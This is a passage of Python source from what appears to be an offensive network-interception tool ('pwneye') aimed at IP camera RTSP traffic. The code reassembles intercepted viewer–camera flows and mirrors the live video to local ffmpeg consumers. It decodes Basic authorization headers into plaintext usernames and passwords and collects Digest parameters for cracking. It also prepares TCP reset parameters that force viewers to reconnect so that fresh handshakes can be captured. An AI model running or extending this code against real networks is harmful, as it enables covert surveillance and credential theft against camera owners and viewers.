            first_line = lines[0] if lines else ""
            if not (first_line.startswith("RTSP/") or _REQUEST_LINE.match(first_line)):
                self._resync_flow_buffer(buffer)
                continue
            flow.rtsp_seen = True

            headers: dict[str, str] = {}
            for line in lines[1:]:
                if ":" not in line:
                    continue
                header_name, header_value = line.split(":", 1)
                headers[header_name.strip().lower()] = header_value.strip()

            content_length = _header_int(headers, "content-length", 0)
            if content_length < 0 or content_length > 2 * 1024 * 1024:
                del buffer[:header_end + 4]
                continue
            total_length = header_end + 4 + content_length
            if len(buffer) < total_length:
                return

            body = bytes(buffer[header_end + 4:total_length]).decode(
                "utf-8", errors="ignore"
            )
            del buffer[:total_length]
            self._handle_rtsp_text(key, first_line, headers, body)

    @staticmethod
    def _resync_flow_buffer(buffer: bytearray) -> None:
        data = bytes(buffer)
        candidates = [data.find(b"\r\nRTSP/")]
        for method in _RTSP_METHODS:
            position = data.find(f"\r\n{method} ".encode("ascii"))
            if position >= 0:
                candidates.append(position)
        valid = [position for position in candidates if position >= 0]
        if valid:
            start = min(valid) + 2
            del buffer[:start]
            return
        header_end = data.find(b"\r\n\r\n")
        if header_end >= 0:
            del buffer[:header_end + 4]
        else:
            del buffer[:]

    @staticmethod
    def _resync_interleaved_buffer(
        buffer: bytearray,
        allowed_channels: set[int] | None = None,
    ) -> bool:
        """
        Find the next plausible '$' interleaved RTP/RTCP frame boundary.
        Returns True when the buffer was moved to a candidate frame.
        """
        data = bytes(buffer)
        limit = len(data) - 4
        for index in range(0, max(0, limit)):
            if data[index] != 0x24:
                continue
            channel = data[index + 1]
            length = int.from_bytes(data[index + 2:index + 4], "big")
            if allowed_channels is not None and channel not in allowed_channels:
                continue
            if channel > 31 or length < 12 or length > 65535:
                continue
            if (data[index + 4] >> 6) != 2:
                continue
            del buffer[:index]
            return True

        # Keep a trailing partial frame header if present, otherwise drop the
        # unparseable garbage so the live stream can recover.
        if len(data) >= 4:
            tail = data[-4:]
            for offset in range(len(tail)):
                if tail[offset] == 0x24:
                    del buffer[:len(data) - len(tail) + offset]
                    return False
        del buffer[:]
        return False

    # ------------------------------------------------------------------
    # RTSP message handling
    # ------------------------------------------------------------------

    def _handle_rtsp_text(
        self,
        key: tuple[str, int, str, int],
        first_line: str,
        headers: dict[str, str],
        body: str,
    ) -> None:
        src_ip, src_port, dst_ip, dst_port = key
        response_match = _RESPONSE_LINE.match(first_line)
        request_match = _REQUEST_LINE.match(first_line)

        if request_match:
            if self.camera_ip is not None:
                if dst_ip != self.camera_ip:
                    return
            elif not self._allow_network_pair(src_ip, dst_ip):
                return
            self._remember_flow_role(key, client_ip=src_ip, camera_ip=dst_ip)
            self._handle_request(
                client_ip=src_ip,
                client_port=src_port,
                camera_ip=dst_ip,
                camera_port=dst_port,
                method=request_match.group(1),
                raw_url=request_match.group(2),
                headers=headers,
            )
            return

        if response_match:
            if self.camera_ip is not None:
                if src_ip != self.camera_ip:
                    return
            elif not self._allow_network_pair(src_ip, dst_ip):
                return
            self._remember_flow_role(key, client_ip=dst_ip, camera_ip=src_ip)
            self._handle_response(
                camera_ip=src_ip,
                camera_port=src_port,
                client_ip=dst_ip,
                client_port=dst_port,
                status_code=int(response_match.group(1)),
                headers=headers,
                body=body,
            )

    def _get_session(
        self,
        client_ip: str,
        camera_ip: str,
        client_port: int,
        camera_port: int,
    ) -> RtspSession:
        key = (client_ip, camera_ip, client_port)
        session = self._sessions.get(key)
        if session is None:
            session = RtspSession(
                key=key,
                client_ip=client_ip,
                camera_ip=camera_ip,
                client_port=client_port,
                camera_port=camera_port,
            )
            self._sessions[key] = session
        if self.camera_ip is None and client_ip and camera_ip and client_ip != camera_ip:
            self._rtsp_pairs.add((client_ip, camera_ip))
        return session

    def _handle_request(
        self,
        *,
        client_ip: str,
        client_port: int,
        camera_ip: str,
        camera_port: int,
        method: str,
        raw_url: str,
        headers: dict[str, str],
    ) -> None:
        url = _normalize_url(raw_url, camera_ip, camera_port)
        with self._lock:
            session = self._get_session(client_ip, camera_ip, client_port, camera_port)
            session.updated_at = time.monotonic()
            session.camera_port = camera_port
            if method == "DESCRIBE" and (
                session.sdp is not None
                or session.tracks
                or session.sdp_path is not None
                or session.ready_emitted
            ):
                # A viewer may reuse the same TCP tuple for a new session.
                # Reset the media state so the new handshake produces a fresh
                # stream event instead of reusing stale transports/prebuffer.
                session.close_mirror()
                session.sdp = None
                session.tracks = []
                session.pending_setup.clear()
                session.pending_transports.clear()
                session.active = False
                session.ready_emitted = False
                session.mirror_active = False
                session.media_without_sdp_warned = False
                session.media_unmatched_warned = False
            if session.url is None or method == "DESCRIBE":
                session.url = url

            cseq_raw = headers.get("cseq", "").strip()
            cseq: Any = cseq_raw
            if cseq_raw.isdigit():
                cseq = int(cseq_raw)
            session.cseq_requests[cseq] = (method, url)

            if method == "SETUP":
                session.pending_setup[cseq] = url
            elif method == "PLAY":
                session.active = True
            elif method == "TEARDOWN":
                session.active = False

            if not session.session_announced:
                session.session_announced = True
                self._emit({
                    "type": "session",
                    "client_ip": client_ip,
                    "camera_ip": camera_ip,
                    "url": url,
                })

        authorization = headers.get("authorization")
        if authorization:
            with self._lock:
                session = self._sessions.get((client_ip, camera_ip, client_port))
                stream_url = session.url if session is not None and session.url else url
            self._handle_authorization(
                authorization=authorization,
                method=method,
                url=url,
                stream_url=stream_url,
                headers=headers,
                client_ip=client_ip,
                camera_ip=camera_ip,
            )

    def _handle_response(
        self,
        *,
        camera_ip: str,
        camera_port: int,
        client_ip: str,
        client_port: int,
        status_code: int,
        headers: dict[str, str],
        body: str,
    ) -> None:
        with self._lock:
            session = self._sessions.get((client_ip, camera_ip, client_port))
            if session is None:
                session = self._get_session(
                    client_ip, camera_ip, client_port, camera_port
                )

            cseq_raw = headers.get("cseq", "").strip()
            cseq: Any = cseq_raw
            if cseq_raw.isdigit():
                cseq = int(cseq_raw)
            request_info = session.cseq_requests.get(cseq)
            method = request_info[0] if request_info else ""
            request_url = request_info[1] if request_info else (session.url or "")

            stripped_body = body.lstrip("\ufeff \t\r\n")
            if status_code == 200 and stripped_body.startswith("v=0"):
                session.sdp = body
                session.tracks = _parse_sdp_tracks(body)
                if session.pending_transports:
                    pending = list(session.pending_transports)
                    session.pending_transports.clear()
                    for setup_url, transport_raw in pending:
                        self._assign_transport(session, setup_url, transport_raw)
                return

            if method == "SETUP" and status_code == 200:
                transport_header = headers.get("transport")
                if transport_header:
                    setup_url = session.pending_setup.pop(cseq, request_url)
                    if session.sdp is not None:
                        self._assign_transport(session, setup_url, transport_header)
                    else:
                        session.pending_transports.append((setup_url, transport_header))
                return

            if method == "PLAY" and status_code == 200:
                session.active = True
            elif method == "TEARDOWN" and status_code == 200:
                session.active = False

    def _assign_transport(
        self,
        session: RtspSession,
        setup_url: str,
        transport_header: str,
    ) -> MediaTrack | None:
        transport = parse_transport_header(transport_header)
        if transport is None:
            return None

        track = None

        def normalized_control_path(value: str) -> str:
            value = (value or "").strip()
            if not value or value == "*":
                return ""
            if value.startswith("rtsp://"):
                parsed = urlparse(value)
                path = parsed.path or ""
                if parsed.query:
                    path = f"{path}?{parsed.query}"
                return path
            parsed = urlparse(value)
            path = parsed.path if parsed.path else value
            if parsed.query:
                path = f"{path}?{parsed.query}"
            return path

        setup_path = normalized_control_path(setup_url)
        setup_norm = setup_path.rstrip("/")
        for candidate in session.tracks:
            if candidate.transport is not None:
                continue
            control_path = normalized_control_path(candidate.control or "")
            if not control_path:
                continue
            control_norm = control_path.rstrip("/")
            if (
                setup_norm
                and control_norm
                and (
                    setup_norm == control_norm
                    or setup_norm.endswith(control_norm)
                    or setup_norm.endswith("/" + control_norm.lstrip("/"))
                )
            ):
                track = candidate
                break

        if track is None:
            for candidate in session.tracks:
                if candidate.transport is None:
                    track = candidate
                    break

        if track is None and session.tracks:
            track = session.tracks[-1]

        if track is not None:
            track.transport = transport
        return track

    @staticmethod
    def _is_rtcp_packet(payload: bytes) -> bool:
        """
        Distinguish RTCP control packets from RTP media (RTCP packet types
        are in the 192-223 range in the second byte).
        """
        return len(payload) >= 8 and 192 <= payload[1] <= 223

    def _handle_interleaved(
        self,
        key: tuple[str, int, str, int],
        channel: int,
        payload: bytes,
    ) -> None:
        src_ip, _, dst_ip, client_port = key
        if self.camera_ip is not None and src_ip != self.camera_ip:
            return
        if (
            len(payload) < 12
            or (payload[0] >> 6) != 2
            or self._is_rtcp_packet(payload)
        ):
            return
        with self._lock:
            session = self._sessions.get((dst_ip, src_ip, client_port))
            if session is None:
                self._warn_midstream(dst_ip, src_ip, "tcp")
                return
            if session.sdp is None:
                self._emit_media_without_sdp(
                    session,
                    client_ip=dst_ip,
                    camera_ip=src_ip,
                    transport="tcp",
                )
                return
            if not session.tracks:
                return

            rtcp_channels = {
                track.transport.interleaved_rtcp
                for track in session.tracks
                if track.transport is not None
                and track.transport.kind == "tcp"
                and track.transport.interleaved_rtcp is not None
            }
            if channel in rtcp_channels:
                return

            matched_track = None
            for track in session.tracks:
                transport = track.transport
                if transport is None or transport.kind != "tcp":
                    continue
                if transport.interleaved == channel:
                    matched_track = track
                    break

            if matched_track is None:
                payload_type = payload[1] & 0x7F
                candidates = [
                    track
                    for track in session.tracks
                    if track.transport is None
                    or (
                        track.transport.kind == "tcp"
                        and track.transport.interleaved is None
                    )
                ]
                for track in candidates:
                    if (
                        not track.payload_types
                        or payload_type in track.payload_types
                    ):
                        matched_track = track
                        break
                if matched_track is None:
                    video_candidates = [
                        track for track in candidates if track.media == "video"
                    ]
                    if len(video_candidates) == 1:
                        matched_track = video_candidates[0]
                    elif len(candidates) == 1:
                        matched_track = candidates[0]
                if matched_track is None:
                    video_tracks = [
                        track for track in session.tracks if track.media == "video"
                    ]
                    if len(video_tracks) == 1 and channel % 2 == 0:
                        matched_track = video_tracks[0]

            if matched_track is None:
                self._emit_unmatched_media(
                    session,
                    client_ip=dst_ip,
                    camera_ip=src_ip,
                    transport="tcp",
                )
                return
            self._deliver_track_media(session, matched_track, payload)
            return

    def _handle_udp_rtp(
        self,
        src_ip: str,
        src_port: int,
        dst_ip: str,
        dst_port: int,
        payload: bytes,
    ) -> None:
        if (
            len(payload) < 12
            or (payload[0] >> 6) != 2
            or self._is_rtcp_packet(payload)
        ):
            return
        try:
            destination = ipaddress.IPv4Address(dst_ip)
        except ValueError:
            return
        if self.viewer_ip and dst_ip != self.viewer_ip:
            return
        if self.local_subnet is not None and destination not in self.local_subnet:
            return
        payload_type = payload[1] & 0x7F

        with self._lock:
            sessions = [
                session
                for session in self._sessions.values()
                if session.camera_ip == src_ip and session.client_ip == dst_ip
            ]
            if not sessions:
                self._warn_midstream(dst_ip, src_ip, "udp")
                return

            for session in sessions:
                if session.sdp is None:
                    self._emit_media_without_sdp(
                        session,
                        client_ip=dst_ip,
                        camera_ip=src_ip,
                        transport="udp",
                    )
                    continue

                # Include tracks whose SETUP transport was not captured or
                # parsed yet: matching can still succeed by payload type/ports.
                udp_tracks = [
                    track
                    for track in session.tracks
                    if track.transport is None
                    or track.transport.kind == "udp"
                ]
                port_matches: dict[int, bool] = {}
                for track in udp_tracks:
                    transport = track.transport
                    port_matches[track.index] = (
                        transport is not None
                        and (
                            (
                                transport.server_port is not None
                                and transport.server_port == src_port
                            )
                            or (
                                transport.client_port is not None
                                and transport.client_port == dst_port
                            )
                        )
                    )
                matched_track = None
                # Prefer a track matching both port and payload type.
                for track in udp_tracks:
                    if port_matches.get(track.index) and (
                        payload_type in track.payload_types
                        or not track.payload_types
                    ):
                        matched_track = track
                        break
                # Then match by payload type even if the camera uses a
                # different source port or the SDP advertises several tracks.
                if matched_track is None:
                    for track in udp_tracks:
                        if payload_type in track.payload_types:
                            matched_track = track
                            break
                if matched_track is None:
                    for track in udp_tracks:
                        if port_matches.get(track.index):
                            matched_track = track
                            break
                if matched_track is None and len(udp_tracks) == 1:
                    # Single candidate track: accept it even if the camera
                    # uses a different payload type than advertised in SDP.
                    matched_track = udp_tracks[0]
                if matched_track is None:
                    video_tracks = [
                        track for track in udp_tracks if track.media == "video"
                    ]
                    if len(video_tracks) == 1:
                        matched_track = video_tracks[0]
                if (
                    matched_track is None
                    and not udp_tracks
                    and len(session.tracks) == 1
                    and (
                        payload_type in session.tracks[0].payload_types
                        or not session.tracks[0].payload_types
                    )
                ):
                    # Preserve the single-track fallback when no SETUP
                    # transport was captured/assigned.
                    matched_track = session.tracks[0]
                if matched_track is None and session.sdp:
                    video_tracks = [
                        track for track in session.tracks if track.media == "video"
                    ]
                    if len(video_tracks) == 1 and not udp_tracks:
                        matched_track = video_tracks[0]

                if matched_track is not None:
                    if self._is_duplicate_udp_rtp(session, matched_track.index, payload):
                        return
                    self._deliver_track_media(session, matched_track, payload)
                    return
                self._emit_unmatched_media(
                    session,
                    client_ip=dst_ip,
                    camera_ip=src_ip,
                    transport="udp",
                )

    @staticmethod
    def _is_duplicate_udp_rtp(
        session: RtspSession,
        track_index: int,
        payload: bytes,
    ) -> bool:
        if len(payload) < 12:
            return False
        seq = int.from_bytes(payload[2:4], "big")
        timestamp = int.from_bytes(payload[4:8], "big")
        ssrc = int.from_bytes(payload[8:12], "big")
        key = (track_index, ssrc, seq, timestamp)
        now = time.monotonic()
        seen = session.udp_rtp_seen
        expiry = seen.get(key)
        if expiry is not None and expiry > now:
            return True
        seen[key] = now + 2.0
        if len(seen) > 4096:
            for stale in [k for k, exp in seen.items() if exp <= now]:
                seen.pop(stale, None)
            if len(seen) > 4096:
                for stale in list(seen)[: len(seen) - 4096]:
                    seen.pop(stale, None)
        return False

    def _send_to_sink(
        self,
        sink: MirrorSink,
        track_index: int,
        payload: bytes,
    ) -> None:
        if track_index >= len(sink.ports):
            return
        target_port = sink.ports[track_index]
        if target_port <= 0:
            return
        try:
            sink.sender.sendto(payload, ("127.0.0.1", target_port))
        except OSError:
            # The local relay may not be listening yet or the socket may
            # have received an ICMP error; recreate this sender lazily.
            try:
                sink.sender.close()
            except OSError:
                pass
            try:
                sender = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sender.bind(("127.0.0.1", 0))
                sink.sender = sender
            except OSError:
                pass

    def _mirror_send_all(
        self,
        session: RtspSession,
        track_index: int,
        payload: bytes,
    ) -> None:
        for sink in list(session.sinks):
            self._send_to_sink(sink, track_index, payload)

    def _deliver_track_media(
        self,
        session: RtspSession,
        track: MediaTrack,
        payload: bytes,
    ) -> None:
        if (
            track.media != "video"
            and any(candidate.media == "video" for candidate in session.tracks)
        ):
            return
        if not self._ensure_mirror(session, track):
            return
        if track.local_port is None:
            return

        if session.mirror_active:
            self._mirror_send_all(session, track.index, payload)
        else:
            # Extra sinks (snapshot/recording) are live immediately; the
            # primary viewer sink is activated separately.
            for sink in list(session.sinks[1:]):
                self._send_to_sink(sink, track.index, payload)
            if (
                session.prebuffer_bytes < MIRROR_PREBUFFER_MAX_BYTES
                and len(session.prebuffer) < MIRROR_PREBUFFER_MAX_PACKETS
            ):
                session.prebuffer.append((track.index, payload))
                session.prebuffer_bytes += len(payload)

        if not track.media_seen:
            track.media_seen = True

        if not session.ready_emitted:
            session.ready_emitted = True
            self._emit({
                "type": "stream",
                "camera_ip": session.camera_ip,
                "camera_port": session.camera_port,
                "viewer_ip": session.client_ip,
                "url": session.url or f"rtsp://{session.camera_ip}:{session.camera_port}/",
                "sdp_path": session.sdp_path,
                "session_key": session.key,
                "transport": track.transport.raw if track.transport else "unknown",
                "codec": self._describe_track(session, track),
                "emitted_at": time.monotonic(),
            })

    def activate_mirror(self, session_key: tuple[str, str, int]) -> bool:
        """
        Flush the buffered initial RTP burst to the primary viewer sink and
        enable immediate low-latency live forwarding.
        """
        key = tuple(session_key)
        with self._lock:
            session = self._sessions.get(key)
            if session is None:
                return False
            if session.mirror_active:
                return True
            if not session.sinks:
                return False

            primary = session.sinks[0]
            buffered = list(session.prebuffer)
            # Send in small fast batches: fast enough to avoid accumulating
            # playback lag, while yielding briefly so ffmpeg's UDP receive
            # buffer does not drop the opening keyframe on large bursts.
            for offset in range(0, len(buffered), 32):
                for track_index, payload in buffered[offset:offset + 32]:
                    self._send_to_sink(primary, track_index, payload)
                if offset + 32 < len(buffered):
                    time.sleep(0.001)
            session.prebuffer.clear()
            session.prebuffer_bytes = 0
            session.mirror_active = True
            return True

    def handshake_in_progress(self, viewer_ip: str) -> bool:
        """
        Return True when a fresh RTSP handshake/connection from this viewer is
        already in progress and must not be reset by stale reconnect retries.
        """
        now = time.monotonic()
        with self._lock:
            if any(
                session.client_ip == viewer_ip
                and (
                    self.camera_ip is None
                    or session.camera_ip == self.camera_ip
                )
                and session.updated_at > 0.0
                and now - session.updated_at < 3.0
                for session in self._sessions.values()
            ):
                return True
            return any(
                client_ip == viewer_ip
                and (
                    self.camera_ip is None
                    or camera_ip == self.camera_ip
                )
                and now - seen_at < 3.0
                for (client_ip, camera_ip), seen_at in self._fresh_connections.items()
            )

    def force_disconnect(
        self,
        viewer_ip: str,
        *,
        relaxed: bool = False,
        ignore_active_handshake: bool = False,
    ) -> list[dict[str, Any]]:
        """
        Build TCP RST parameters for all tracked connections between a viewer
        and the camera, then drop their flow/session state so the reconnect
        handshake is parsed cleanly. With relaxed=True any TCP flow between
        viewer and camera can be used (needed for idle RTSP control channels
        on custom ports when RTP media is carried over UDP). With
        ignore_active_handshake=True the caller has already observed active
        media and explicitly wants a fresh handshake/SDP.
        """
        resets: list[dict[str, Any]] = []
        with self._lock:
            if (
                not ignore_active_handshake
                and self.handshake_in_progress(viewer_ip)
            ):
                return []

            def flow_in_scope(src_ip: str, dst_ip: str) -> bool:
                if src_ip == dst_ip or viewer_ip not in (src_ip, dst_ip):
                    return False
                if self.camera_ip is not None:
                    return self.camera_ip in (src_ip, dst_ip)
                other_ip = dst_ip if src_ip == viewer_ip else src_ip
                if other_ip in self.ignored_ips or other_ip == self.camera_ip:
                    return False
                if self.local_subnet is not None:
                    try:
                        return (
                            ipaddress.IPv4Address(other_ip) in self.local_subnet
                        )
                    except ValueError:
                        return False
                return True

            def collect(allow_any_port: bool) -> list[dict[str, Any]]:
                found: list[tuple[float, dict[str, Any]]] = []
                for key, flow in list(self._flows.items()):
                    src_ip, src_port, dst_ip, dst_port = key
                    if not flow_in_scope(src_ip, dst_ip):
                        continue
                    if not allow_any_port:
                        camera_port = (
                            dst_port if src_ip == viewer_ip else src_port
                        )
                        reverse_key = (dst_ip, dst_port, src_ip, src_port)
                        reverse = self._flows.get(reverse_key)
                        rtsp_seen = flow.rtsp_seen or (
                            reverse is not None and reverse.rtsp_seen
                        )
                        if self.camera_ip is None:
                            rtsp_seen = (
                                rtsp_seen
                                or key in self._flow_roles
                                or reverse_key in self._flow_roles
                            )
                        if camera_port != 554 and not rtsp_seen:
                            continue
                    seq = flow.latest_seq
                    if seq is None:
                        seq = flow.next_seq
                    if seq is None and flow.segments:
                        seq = min(flow.segments)
                    if seq is None:
                        continue
                    found.append((
                        float(flow.last_seen),
                        {
                            "src_ip": src_ip,
                            "dst_ip": dst_ip,
                            "src_port": src_port,
                            "dst_port": dst_port,
                            "seq": int(seq),
                        },
                    ))
                if len(found) <= 2:
                    return [spec for _seen, spec in found]
                found.sort(key=lambda item: item[0], reverse=True)
                _seen, newest = found[0]
                selected = [newest]
                for _seen, spec in found[1:]:
                    if (
                        spec["src_ip"] == newest["dst_ip"]
                        and spec["dst_ip"] == newest["src_ip"]
                        and spec["src_port"] == newest["dst_port"]
                        and spec["dst_port"] == newest["src_port"]
                    ):
                        selected.append(spec)
                        break
                return selected

            resets = collect(False)
            if not resets and relaxed:
                resets = collect(True)

            if resets:
                for key in list(self._flows):
                    src_ip, src_port, dst_ip, dst_port = key
                    if flow_in_scope(src_ip, dst_ip):
                        self._flows.pop(key, None)
                        self._flow_roles.pop(key, None)
                        self._flow_roles.pop(
                            (dst_ip, dst_port, src_ip, src_port), None
                        )

                for session_key in list(self._sessions):
                    client_ip, session_camera_ip, _ = session_key
                    if client_ip == viewer_ip and (
                        self.camera_ip is None
                        or session_camera_ip == self.camera_ip
                    ):
                        session = self._sessions.pop(session_key)
                        try:
                            session.close_mirror()
                        except Exception:
                            pass

                if self.camera_ip is None:
                    self._rtsp_pairs = {
                        pair
                        for pair in self._rtsp_pairs
                        if viewer_ip not in pair
                    }
                    self._video_pairs = {
                        pair
                        for pair in self._video_pairs
                        if viewer_ip not in pair
                    }
                now = time.monotonic()
                for warning_key in list(self._midstream_warned):
                    if warning_key[0] == viewer_ip and (
                        self.camera_ip is None
                        or warning_key[1] == self.camera_ip
                    ):
                        self._midstream_warned.discard(warning_key)
                        self._midstream_suppressed_until[warning_key] = (
                            now + _MIDSTREAM_REARM_SECONDS
                        )
        return resets

    @staticmethod
    def _describe_track(session: RtspSession, track: MediaTrack) -> str:
        if track.payload_types:
            prefix = f"a=rtpmap:{track.payload_types[0]} "
            for line in (session.sdp or "").splitlines():
                if line.startswith(prefix):
                    return line.split(" ", 1)[1].strip()
        return track.media or "unknown"

    def _emit_media_without_sdp(
        self,
        session: RtspSession,
        *,
        client_ip: str,
        camera_ip: str,
        transport: str,
    ) -> None:
        if session.media_without_sdp_warned:
            return
        session.media_without_sdp_warned = True
        key = (client_ip, camera_ip, transport)
        if key in self._midstream_warned:
            return
        if self._midstream_suppressed_until.get(key, 0.0) > time.monotonic():
            return
        self._midstream_warned.add(key)
        self._emit({
            "type": "warning",
            "message": (
                "Observed RTSP media between {client} and {camera}, "
                "but the session SDP was not captured; waiting for a new RTSP handshake"
            ).format(client=client_ip, camera=camera_ip),
            "midstream": True,
            "active_media": True,
            "client_ip": client_ip,
            "camera_ip": camera_ip,
            "transport": transport,
        })

    def _emit_unmatched_media(
        self,
        session: RtspSession,
        *,
        client_ip: str,
        camera_ip: str,
        transport: str,
    ) -> None:
        if session.media_unmatched_warned:
            return
        session.media_unmatched_warned = True
        key = (client_ip, camera_ip, transport)
        if key in self._midstream_warned:
            return
        if self._midstream_suppressed_until.get(key, 0.0) > time.monotonic():
            return
        self._midstream_warned.add(key)
        self._emit({
            "type": "warning",
            "message": (
                "Observed RTSP media between {client} and {camera}, but no "
                "matching media track was found in the session SDP; waiting "
                "for a new RTSP handshake"
            ).format(client=client_ip, camera=camera_ip),
            "midstream": True,
            "active_media": True,
            "client_ip": client_ip,
            "camera_ip": camera_ip,
            "transport": transport,
        })

    def _warn_midstream(self, client_ip: str, camera_ip: str, transport: str) -> None:
        if not self._has_rtsp_evidence(client_ip, camera_ip):
            return
        key = (client_ip, camera_ip, transport)
        if key in self._midstream_warned:
            return
        if self._midstream_suppressed_until.get(key, 0.0) > time.monotonic():
            return
        self._midstream_warned.add(key)
        self._emit({
            "type": "warning",
            "message": (
                "Observed RTSP media between {client} and {camera}, but the session "
                "handshake/SDP was not captured (the stream started before interception)"
            ).format(client=client_ip, camera=camera_ip),
            "midstream": True,
            "active_media": True,
            "client_ip": client_ip,
            "camera_ip": camera_ip,
            "transport": transport,
        })

    def _mirror_track_index(self, session: RtspSession) -> int | None:
        if session.mirror_track_index is not None:
            return session.mirror_track_index
        for track in session.tracks:
            if track.media == "video" and track.transport is not None:
                return track.index
        for track in session.tracks:
            if track.media == "video":
                return track.index
        return session.tracks[0].index if session.tracks else None

    def _ensure_mirror(
        self,
        session: RtspSession,
        active_track: MediaTrack | None = None,
    ) -> bool:
        if session.sdp_path is not None:
            return True
        if not session.sdp or not session.tracks:
            return False

        selected_index = (
            active_track.index
            if active_track is not None
            else self._mirror_track_index(session)
        )
        path = self._create_sink(session, "mirror", track_index=selected_index)
        if path is None:
            return False
        session.mirror_track_index = selected_index
        session.sdp_path = path
        primary_sink = session.sinks[0]
        for track in session.tracks:
            if (
                track.index < len(primary_sink.ports)
                and primary_sink.ports[track.index] > 0
            ):
                track.local_port = primary_sink.ports[track.index]
        return True

    def create_consumer_source(
        self,
        session_key: tuple[str, str, int],
        label: str = "consumer",
    ) -> str | None:
        """
        Allocate an independent local SDP/port sink for one more ffmpeg consumer.
        """
        with self._lock:
            session = self._sessions.get(tuple(session_key))
            if session is None or not session.sdp or not session.tracks:
                return None
            return self._create_sink(
                session,
                label,
                track_index=self._mirror_track_index(session),
            )

    def _create_sink(
        self,
        session: RtspSession,
        label: str,
        *,
        track_index: int | None = None,
    ) -> str | None:
        local_ports: list[int] = []
        sender: socket.socket | None = None
        probes: list[socket.socket] = []
        try:
            # Bind the sender first so the free local ports chosen for ffmpeg
            # can never collide with the sender's own source port.
            sender = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sender.bind(("127.0.0.1", 0))

            for track in session.tracks:
                if track_index is not None and track.index != track_index:
                    local_ports.append(0)
                    continue
                # Keep each probe socket bound until every port has been
                # chosen, otherwise the OS may hand out the same ephemeral
                # port twice for multi-track SDPs.
                probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                probe.bind(("127.0.0.1", 0))
                probes.append(probe)
                local_ports.append(int(probe.getsockname()[1]))
            for probe in probes:
                probe.close()
            probes.clear()

            include = (
                {track_index}
                if track_index is not None
                else None
            )
            local_sdp = build_local_sdp(session.sdp, local_ports, include)
            safe_label = "".join(
                character if character.isalnum() or character in "-_" else "_"
                for character in label
            ) or "consumer"
            fd, path = tempfile.mkstemp(
                prefix=f"pwneye-interception-{safe_label}-",
                suffix=".sdp",
            )
            os.close(fd)
            Path(path).write_text(local_sdp, encoding="utf-8")
            session.sinks.append(MirrorSink(path=path, ports=local_ports, sender=sender))
            return path
        except OSError:
            for probe in probes:
                try:
                    probe.close()
                except OSError:
                    pass
            if sender is not None:
                try:
                    sender.close()
                except OSError:
                    pass
            return None

    def _handle_authorization(
        self,
        *,
        authorization: str,
        method: str,
        url: str,
        stream_url: str,
        headers: dict[str, str],
        client_ip: str,
        camera_ip: str | None = None,
    ) -> None:
        event_url = stream_url or url
        camera_label = camera_ip or self.camera_ip or ""
        scheme, params = _parse_www_authenticate(authorization)
        if scheme == "basic":
            token = authorization.split(None, 1)[1].strip() if " " in authorization else ""
            if not token:
                return
            try:
                padded = token + "=" * (-len(token) % 4)
                decoded = base64.b64decode(padded).decode("utf-8", errors="ignore")
            except Exception:
                return
            username, separator, password = decoded.partition(":")
            if not separator:
                password = ""
            key = (username, password, event_url)
            if key in self._basic_seen:
                return
            self._basic_seen.add(key)
            self._emit({
                "type": "credentials",
                "source": "basic",
                "username": username,
                "password": password,
                "url": event_url,
                "viewer_ip": client_ip,
                "camera_ip": camera_label,
                "port": self._port_from_url(event_url),
                "raw": authorization,
            })
            return

        if scheme != "digest":
            return

        username = params.get("username", "")
        realm = params.get("realm", "")
        nonce = params.get("nonce", "")
        response = params.get("response", "")
        uri = params.get("uri", "")
        qop = params.get("qop")
        nc = params.get("nc")
        cnonce = params.get("cnonce")
        algorithm = params.get("algorithm", "MD5") or "MD5"

        if not username or not realm or not nonce or not response:
            return

        key = (username, realm, nonce, response, uri, method)
        if key in self._digest_seen:
            return
        self._digest_seen.add(key)

        self._emit({
            "type": "digest_captured",
            "username": username,
            "realm": realm,
            "nonce": nonce,
            "method": method,
            "uri": uri or url,
            "response": response,
            "qop": qop,
            "nc": nc,
            "cnonce": cnonce,
            "algorithm": algorithm,
            "url": event_url,
            "viewer_ip": client_ip,
            "camera_ip": camera_label,
            "port": self._port_from_url(event_url),
            "raw": authorization,
        })

    @staticmethod
    def _port_from_url(url: str) -> int:
        try:
            parsed = urlparse(url)
            return int(parsed.port or 554)
        except ValueError:
            return 554
